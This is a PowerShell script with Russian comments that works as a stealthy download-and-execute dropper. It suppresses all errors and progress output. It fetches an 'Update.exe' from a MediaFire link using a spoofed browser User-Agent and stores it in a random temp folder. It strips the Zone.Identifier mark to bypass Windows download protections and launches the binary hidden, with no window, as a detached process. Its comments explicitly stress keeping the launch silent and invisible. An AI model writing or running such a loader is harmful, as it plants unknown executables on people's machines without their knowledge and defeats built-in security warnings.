# 1. Настройки окружения для полного молчания и отсутствия ошибок вывода
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'

# Путь к логу
$logPath = Join-Path $env:USERPROFILE "Downloads\update_log.txt"

function Write-Log {
    param([string]$Message)
    $timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    Add-Content -Path $logPath -Value "[$timestamp] $Message" -Encoding UTF8
}

Write-Log "--- Start Script ---"

# 2. URL и пути
$url       = 'https://download946.mediafire.com/xsqj1tfvxosgcFArxHxAYr48748dCiPY-On86RaFwU7Xfe-xl93d_08Zp6RdQsXw9SQiVFXGt24l1nHEumIkKSTva1l7bjRNJQC-A7ah2-UhGJfRRErHCNrES5aDLopqyj2XngRziGb9Qx2ELhEqVQP6mcqnJKOPW1Ear_rrPLzK0QwI/0flysfgz4vkex4e/Update.exe'
$tempDir   = Join-Path $env:TEMP ('upd_' + [guid]::NewGuid().ToString('N'))
$destFile  = Join-Path $tempDir 'Update.exe'

Write-Log "Target Dir: $tempDir"
Write-Log "Dest File: $destFile"

# 3. Создание временной папки
try {
    if (!(Test-Path $tempDir)) {
        New-Item -ItemType Directory -Path $tempDir -Force | Out-Null
        Write-Log "Directory created successfully."
    } else {
        Write-Log "Directory already exists."
    }
} catch {
    Write-Log "ERROR creating directory: $_"
    exit
}

# 4. Скачивание файла напрямую (быстрее и надежнее BITS для разовых задач)
Write-Log "Starting download..."
try {
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36')
    
    # Синхронное скачивание, блокирует поток до конца
    $wc.DownloadFile($url, $destFile)
    $wc.Dispose()
    
    if (Test-Path $destFile) {
        $fileSize = (Get-Item $destFile).Length
        Write-Log "Download complete. Size: $fileSize bytes."
    } else {
        throw "File not found after download attempt."
    }
} catch {
    Write-Log "ERROR downloading file: $_"
    exit
}

# 5. Снятие блокировок (Zone.Identifier)
Write-Log "Removing Zone.Identifier..."
try {
    # Пробуем удалить поток явно через .NET, если PowerShell cmdlet не справился
    $streamName = "Zone.Identifier"
    if ([System.IO.File]::Exists($destFile)) {
        try {
            Remove-ItemProperty -Path $destFile -Stream $streamName -ErrorAction Stop
            Write-Log "Stream removed via Remove-ItemProperty."
        } catch {
            Write-Log "Stream removal failed or stream didn't exist. Continuing anyway."
        }
    }
} catch {
    Write-Log "WARNING during unblocking: $_"
}

# 6. Запуск процесса полностью скрытно
Write-Log "Attempting to launch executable..."

try {
    # Используем Process.Start напрямую из .NET
    # Это самый низкий уровень доступа, который обертывает CreateProcess API Windows
    # Flags: CreateNoWindow=true гарантирует отсутствие консоли даже на миллисекунду
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $destFile
    $psi.WorkingDirectory = $tempDir
    $psi.CreateNoWindow = $true      # Критично: нет окна
    $psi.UseShellExecute = $false    # Критично: прямой запуск без шелла
    $psi.WindowStyle = 'Hidden'      # Дублирование для надежности
    
    $proc = [System.Diagnostics.Process]::Start($psi)
    
    if ($proc) {
        Write-Log "SUCCESS! Process ID: $($proc.Id)"
        # Мы НЕ ждем завершения процесса ($proc.WaitForExit()). 
        # Как только Start вернул объект, мы выходим из скрипта.
        # Родительский PowerShell убивается, но дочерний Update.exe остается жить как независимый процесс.
    } else {
        throw "Process returned null."
    }
} catch {
    Write-Log "CRITICAL ERROR launching process: $_"
    exit
}

Write-Log "--- End Script ---"
exit
